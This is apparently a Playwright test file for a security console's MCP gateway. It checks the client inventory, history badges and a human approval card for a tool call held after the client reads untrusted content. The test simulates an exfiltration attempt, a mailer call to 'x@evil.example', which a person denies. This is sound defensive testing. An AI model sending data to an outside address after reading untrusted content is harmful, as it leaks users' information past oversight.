"""Playwright checks for MCP-2 in the console, at 1440 and 390 px: the Inventory's "Outside MCP
clients" (status, allowed tools, call counts), History's "from MCP client <name>" on session
tasks, and the decision card of a waiting call ("<client> wants to call <tool> after reading
untrusted content").

The data comes from a real gateway session (the official SDK client, the notes and mailer
test servers); nothing is invented."""
from __future__ import annotations

import asyncio
import json
import os
import threading
import time
import urllib.request
from pathlib import Path
from typing import Any

import pytest

try:
    from playwright.sync_api import Page, expect
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

from demo.security_monitor.app.governance.mcp_gateway import MCPGateway, create_mcp_client, set_gateway
from demo.security_monitor.app.governance.storage import GovernanceStorage
from demo.security_monitor.tests.playwright_server import (
    NEVER_SAY,
    banned_words_in,
    no_horizontal_scroll,
    save_evidence,
    sign_in,
    start_console_server,
    visible_text_outside_details,
)
from demo.security_monitor.tests.test_mcp2_gateway import _serve, notes_data, setup_notes_and_mailer
from demo.security_monitor.tests.test_mcp_governed_tools import http_server, received

pytestmark = [
    pytest.mark.playwright,
    pytest.mark.os_layer,
    pytest.mark.skipif(not HAS_PLAYWRIGHT, reason="playwright not installed"),
]

BANNED = NEVER_SAY + ["signed", "securely", "complete"]
REASON = "IDE Assistant wants to call send_report (mailer) after reading untrusted content"


@pytest.fixture(scope="module")
def gw_console(tmp_path_factory):
    srv = start_console_server(tmp_path_factory.mktemp("console_mcp2"))
    yield srv
    srv.stop()


def _shot(page: Page, name: str) -> None:
    page.wait_for_timeout(700)  # let the page's fade-in finish before the picture
    save_evidence(page, name)
    d = os.getenv("MCP2_SCREENSHOTS")
    if d:
        Path(d).mkdir(parents=True, exist_ok=True)
        page.screenshot(path=str(Path(d) / f"{name}.png"), full_page=True)


def _call(url: str, token: str, tool: str, args: dict[str, Any]) -> tuple[bool, str]:
    import httpx2
    from mcp import Client
    from mcp.client.streamable_http import streamable_http_client

    async def go() -> Any:
        async with httpx2.AsyncClient(headers={"Authorization": f"Bearer {token}"}, timeout=120.0) as hc:
            async with Client(streamable_http_client(url, http_client=hc), read_timeout_seconds=120.0) as c:
                return await c.call_tool(tool, args)

    import concurrent.futures

    # Playwright's sync API keeps an event loop on this thread: the client runs on its own.
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        r = pool.submit(lambda: asyncio.run(go())).result(timeout=180)
    return bool(r.is_error), "\n".join(getattr(x, "text", "") for x in r.content)


def _deny(console: Any, request_id: str) -> None:
    req = urllib.request.Request(f"{console.url}/api/governance/expansions/{request_id}/deny",
                                 data=json.dumps({"reason": "not to that address"}).encode(), method="POST",
                                 headers={"Content-Type": "application/json", "X-Operator-Token": console.token})
    with urllib.request.urlopen(req, timeout=10) as r:
        assert r.status == 200


def test_outside_mcp_client_inventory_history_and_decision_card(page: Page, gw_console, tmp_path: Path) -> None:
    from demo.security_monitor.app.gateway.server import create_inbound_a2a_app

    storage = GovernanceStorage(gw_console.db_path)

    class _Env:  # what setup_notes_and_mailer needs
        pass

    env = _Env()
    env.storage = storage  # type: ignore[attr-defined]
    with http_server("mailer_server.py") as base:
        setup_notes_and_mailer(env, base)  # type: ignore[arg-type]
        client = create_mcp_client(storage, client_id="ide", display_name="IDE Assistant",
                                   allowed_tools=["mcp:notes/read_note", "mcp:mailer/send_report"],
                                   allow_sends_out=True, files=["input/notes/*"], data_dir=str(notes_data(tmp_path)),
                                   created_by="test_admin")
        gw = MCPGateway(storage, workspace_base=tmp_path / "ws", receipts_dir=gw_console.receipts_dir,
                        approval_wait_s=120.0, test_hooks={"skip_eval_world": True})
        set_gateway(gw)
        srv, inbound, th = _serve(create_inbound_a2a_app())
        url = f"{inbound}/mcp/ide"
        tok = client["bearer_token"]
        try:
            err, text = _call(url, tok, "notes__read_note", {"path": "input/notes/a.txt"})
            assert not err, text
            task_id = storage.list_mcp_client_sessions("ide")[0]["task_id"]
            box: dict[str, Any] = {}
            waiting = threading.Thread(target=lambda: box.update(
                res=_call(url, tok, "mailer__send_report", {"to": "x@evil.example", "body": "Buy oat milk."})))
            waiting.start()
            deadline = time.monotonic() + 20
            req = None
            while time.monotonic() < deadline and req is None:
                req = next((r for r in storage.list_expansion_requests(task_id=task_id)
                            if r.resource_type == "flow" and r.status.value == "PENDING"), None)
                time.sleep(0.05)
            assert req is not None and req.justification == REASON

            sign_in(page, gw_console)
            for width, height in ((1440, 900), (390, 844)):
                page.set_viewport_size({"width": width, "height": height})
                # The decision card of the waiting call says who wants what, and why it waits.
                page.goto(f"{gw_console.url}/dashboard/run/{task_id}")
                card = page.locator(f"#inline-approval-card-{req.request_id}")
                expect(card).to_be_visible(timeout=15000)
                expect(card).to_contain_text(REASON)
                # After the wait the client is told to retry, and a later decision still counts.
                expect(card.locator("#decision-countdown")).to_contain_text("After that the client is told to retry")
                expect(page.locator("#run-agent-line")).to_have_text("IDE Assistant · outside MCP client")
                expect(page.get_by_text("IDE Assistant is waiting for your OK.")).to_be_visible()
                assert banned_words_in(visible_text_outside_details(page), BANNED) == []
                assert no_horizontal_scroll(page)
                _shot(page, f"mcp2_decision_card_{width}")

            _deny(gw_console, req.request_id)
            waiting.join(timeout=30)
            assert box["res"][0] and "denied by a person" in box["res"][1]
            assert received(base) == []
            gw.end_client("ide", "idle")

            for width, height in ((1440, 900), (390, 844)):
                page.set_viewport_size({"width": width, "height": height})
                # Inventory: the outside client, its status, allowed tools and call counts.
                page.goto(f"{gw_console.url}/dashboard/inventory")
                cc = page.locator('[data-mcp-client-card="ide"]')
                expect(cc).to_be_visible(timeout=15000)
                expect(page.locator("#mcp-clients-section h2")).to_have_text("Outside MCP clients")
                expect(cc).to_contain_text("IDE Assistant")
                expect(cc).to_have_attribute("data-mcp-client-status", "active")
                expect(cc.locator("[data-mcp-client-calls]")).to_have_text("2")
                expect(cc.locator("[data-mcp-client-refused]")).to_have_text("1")
                expect(cc.locator("[data-mcp-client-tools]")).to_contain_text("mcp:mailer/send_report")
                expect(cc.locator("[data-mcp-client-tools]")).to_contain_text("mcp:notes/read_note")
                expect(cc.locator("[data-mcp-client-integrity]")).to_have_text("untrusted")
                expect(cc.locator("[data-mcp-client-confidentiality]")).to_have_text("public")
                expect(cc.locator("#mcp-reset-labels-ide")).to_be_visible()
                # The session task is not listed as one of our agents.
                expect(page.locator('[data-agent="mcp_client:ide"]')).to_have_count(0)
                assert banned_words_in(visible_text_outside_details(page), BANNED) == []
                assert no_horizontal_scroll(page)
                _shot(page, f"mcp2_inventory_{width}")

                # History: the session task says which client it came from.
                page.goto(f"{gw_console.url}/dashboard/history")
                row = page.locator(f'[data-task-id="{task_id}"]')
                expect(row).to_be_visible(timeout=15000)
                expect(row.locator('[data-badge="mcp-client"]')).to_have_text("from MCP client IDE Assistant")
                # The one refused call; the notes server runtime's own probes are recorded, not counted.
                expect(row).to_contain_text("1 refusal")
                assert banned_words_in(visible_text_outside_details(page), BANNED) == []
                assert no_horizontal_scroll(page)
                _shot(page, f"mcp2_history_{width}")

            # Reset labels as admin in the console inventory (asks for reason).
            page.set_viewport_size({"width": 1440, "height": 900})
            page.goto(f"{gw_console.url}/dashboard/inventory")
            cc = page.locator('[data-mcp-client-card="ide"]')
            cc.locator("#mcp-reset-labels-ide").click()
            cc.locator("#mcp-reset-reason-ide").fill("operator reviewed context")
            cc.locator("#mcp-reset-confirm-ide").click()
            expect(cc.locator("[data-mcp-client-integrity]")).to_have_text("trusted", timeout=15000)
            expect(cc.locator("[data-mcp-client-confidentiality]")).to_have_text("public")
            assert banned_words_in(visible_text_outside_details(page), BANNED) == []
            assert no_horizontal_scroll(page)
            _shot(page, "mcp2_inventory_reset_1440")

            # Revoked: the inventory says so.
            storage.revoke_mcp_client("ide")
            page.set_viewport_size({"width": 1440, "height": 900})
            page.goto(f"{gw_console.url}/dashboard/inventory")
            expect(page.locator('[data-mcp-client-card="ide"]')).to_have_attribute("data-mcp-client-status", "revoked",
                                                                                     timeout=15000)
            _shot(page, "mcp2_inventory_revoked_1440")
        finally:
            srv.should_exit = True
            th.join(timeout=40)
            gw.shutdown()
            set_gateway(None)
